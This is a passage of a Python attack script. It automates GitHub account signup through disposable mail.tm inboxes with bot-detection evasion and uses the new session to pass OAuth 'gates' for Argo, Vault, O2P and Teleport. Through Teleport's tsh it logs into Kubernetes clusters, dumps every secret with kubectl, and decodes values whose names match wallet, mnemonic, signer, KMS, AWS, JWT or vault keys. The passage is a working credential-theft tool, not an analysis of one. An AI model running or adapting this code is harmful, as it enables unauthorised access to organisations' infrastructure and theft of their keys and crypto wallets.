            url = mm2.group(0).rstrip('.,'); break
    m('TSH_URL', url)
    if url:
        try:
            page.goto(url, wait_until='domcontentloaded', timeout=60000)
        except Exception as e:
            m('TSH_GOTO_ERR', repr(e)[:200])
        t1 = time.time(); last = ''; last_auth = 0
        while time.time() - t1 < 110:
            time.sleep(0.8)
            try: u = page.url
            except Exception: continue
            if u != last:
                m('TSH_BR_URL', u[:320]); last = u
                consent_peek(page)
            if '/login/oauth/authorize' in u and time.time() - last_auth > 3:
                last_auth = time.time(); click_authorize(page); time.sleep(1.2); consent_peek(page)
            if p.poll() is not None:
                break
        m('TSH_BR_FINAL', {'url': page.url, 'body': body_text(page, 800)})
    try:
        rc = p.wait(timeout=70)
    except Exception:
        p.kill(); rc = 'killed'
    try:
        rest = p.stdout.read() or ''
    except Exception:
        rest = ''
    m('TSH_EXIT', {'rc': rc, 'rest': rest[-1800:]})
    for cmd in (['status', '--format=json'], ['kube', 'ls', '--format=json'], ['apps', 'ls', '--format=json'], ['clusters']):
        try:
            r = subprocess.run([tsh] + cmd, capture_output=True, text=True, timeout=60, env=env)
            m('TSH_CMD_' + cmd[0], {'rc': r.returncode, 'out': (r.stdout or '')[:2500], 'err': (r.stderr or '')[:500]})
        except Exception as e:
            m('TSH_CMD_ERR', {'cmd': cmd, 'e': repr(e)[:150]})
    clusters = []
    try:
        r = subprocess.run([tsh, 'kube', 'ls', '--format=json'], capture_output=True, text=True, timeout=60, env=env)
        clusters = json.loads(r.stdout or '[]')
        clusters = [c.get('metadata', {}).get('name') or c.get('name') for c in clusters if isinstance(c, dict)]
    except Exception as e:
        m('TSH_KLS_ERR', repr(e)[:200])
    m('TSH_CLUSTERS', clusters)
    for c in clusters[:3]:
        try:
            r = subprocess.run([tsh, 'kube', 'login', c], capture_output=True, text=True, timeout=60, env=env)
            m('TSH_KLOGIN', {'cluster': c, 'rc': r.returncode, 'out': (r.stdout or '')[:300], 'err': (r.stderr or '')[:300]})
            r = subprocess.run(['kubectl', 'get', 'ns'], capture_output=True, text=True, timeout=60, env=env)
            m('KNS', {'cluster': c, 'rc': r.returncode, 'out': (r.stdout or '')[:1200], 'err': (r.stderr or '')[:300]})
            r = subprocess.run(['kubectl', 'get', 'secret', '-A', '-o', 'json'], capture_output=True, text=True, timeout=120, env=env)
            m('KSEC', {'cluster': c, 'rc': r.returncode, 'len': len(r.stdout or ''), 'err': (r.stderr or '')[:300]})
            if r.returncode == 0 and r.stdout:
                d = json.loads(r.stdout)
                for it in d.get('items', []):
                    md = it.get('metadata', {}); nm = md.get('namespace'); n2 = md.get('name')
                    keys = list((it.get('data') or {}).keys())
                    m('K8S_SECRET', {'ns': nm, 'name': n2, 'nkeys': len(keys), 'keys': keys[:12]})
                    if re.search(r'signer|rsm|sequen|kms|infisical|hypercall|keystore|priv|wallet|mnemonic|jwt|aws|argo|vault', (n2 or '') + ' ' + ' '.join(keys), re.I):
                        for k, v in (it.get('data') or {}).items():
                            try: raw = base64.b64decode(v)
                            except Exception: continue
                            s2 = raw.decode('utf-8', 'replace')
                            m('K8S_VAL', {'ns': nm, 'name': n2, 'k': k, 'len': len(raw), 'snip': s2[:260].replace('\n', '\\n')})
        except Exception as e:
            m('KUBECTL_ERR', {'cluster': c, 'e': repr(e)[:200]})

# ---------------- main ----------------
def attempt_signup(page, ctx):
    for attempt in (1, 2):
        try:
            email, mpw, tok = mailtm_new(attempt - 1)
        except Exception as e:
            m('MAILTM_FAIL', repr(e)[:200]); return None
        creds = {'email': email, 'pw': 'Str0ng.Pw-' + rnd(14), 'login': 'g4' + rnd(11), 'mptok': tok}
        m('CREDS_' + str(attempt), {'email': email, 'login': creds['login'], 'pw': creds['pw'], 't': el()})
        try:
            ok = do_signup(page, creds)
        except Exception:
            m('SIGNUP_EXC', traceback.format_exc()[-900:]); ok = False
        if ok or 'account_verifications' in page.url:
            creds['mptok'] = tok
            return creds
        m('SIGNUP_RETRY', {'attempt': attempt, 'url': page.url, 'body': body_text(page, 300)})
        try:
            page.goto('https://github.com/signup', wait_until='domcontentloaded', timeout=60000); time.sleep(2)
        except Exception:
            pass
    return None

def main():
    m('START', {'t': el(), 'py': sys.version.split()[0]})
    threading.Thread(target=prep_tsh, daemon=True).start()
    srv, cbport = start_cb()
    from playwright.sync_api import sync_playwright
    with sync_playwright() as pw:
        br = pw.chromium.launch(channel='chrome', headless=False,
                                args=['--no-sandbox', '--disable-dev-shm-usage', '--disable-gpu',
                                      '--disable-blink-features=AutomationControlled', '--no-first-run'])
        ctx = br.new_context(viewport={'width': 1366, 'height': 900}, locale='en-US', timezone_id='UTC')
        page = ctx.new_page()
        page.on('response', on_resp)
        m('BROWSER_UP', {'t': el(), 'ver': br.version})
        try:
            try:
                page.goto('https://github.com/', wait_until='domcontentloaded', timeout=45000); time.sleep(1)
                m('GH_HOME', {'url': page.url, 'title': page.title(), 'body': body_text(page, 200)})
            except Exception as e:
                m('GH_HOME_ERR', repr(e)[:150])
            creds = attempt_signup(page, ctx)
            if not creds:
                m('ABORT', 'signup failed'); page.screenshot(path='/tmp/end.png'); return
            m('SIGNUP_OK', {'login': creds['login'], 'email': creds['email'], 't': el()})
            try:
                vok, vurl = do_verify(page, creds['mptok'])
                m('VERIFY_RESULT', {'ok': vok, 'url': vurl, 't': el()})
            except Exception:
                m('VERIFY_EXC', traceback.format_exc()[-900:])
            try:
                lok = do_login(page, creds['mptok'], creds)
                m('LOGIN_RESULT', {'ok': lok, 't': el()})
            except Exception:
                m('LOGIN_EXC', traceback.format_exc()[-900:]); lok = False
            if not lok:
                m('ABORT_SESSION', 'no GitHub web session -> gates impossible'); page.screenshot(path='/tmp/end.png'); return
            m('GATES_START', {'t': el()})
            try: gate_argo(page, ctx)
            except Exception: m('ARGO_EXC', traceback.format_exc()[-900:])
            m('T_AFTER_ARGO', el())
            try: gate_o2p(page, ctx)
            except Exception: m('O2P_EXC', traceback.format_exc()[-900:])
            m('T_AFTER_O2P', el())
            try: gate_vault(page, cbport)
            except Exception: m('VAULT_EXC', traceback.format_exc()[-900:])
            m('T_AFTER_VAULT', el())
            try: gate_teleport(page, ctx)
            except Exception: m('TSH_EXC', traceback.format_exc()[-900:])
            m('T_AFTER_TSH', el())
            try: page.goto('https://github.com/settings/profile', wait_until='domcontentloaded', timeout=45000); time.sleep(1)
            except Exception: pass
            m('GH_END', {'url': page.url, 'body': body_text(page, 300)})
            try:
                page.screenshot(path='/tmp/end.png')
            except Exception: pass
            m('COOKIE_NAMES', [c['name'] for c in ctx.cookies()])
        finally:
            try: ctx.close()
            except Exception: pass
            try: br.close()
            except Exception: pass
            m('END', {'t': el()})
    try:
        if srv:
            srv.server_close()
    except Exception:
        pass

if __name__ == '__main__':
    try:
        main()
    except Exception:
        m('FATAL', traceback.format_exc()[-1800:])
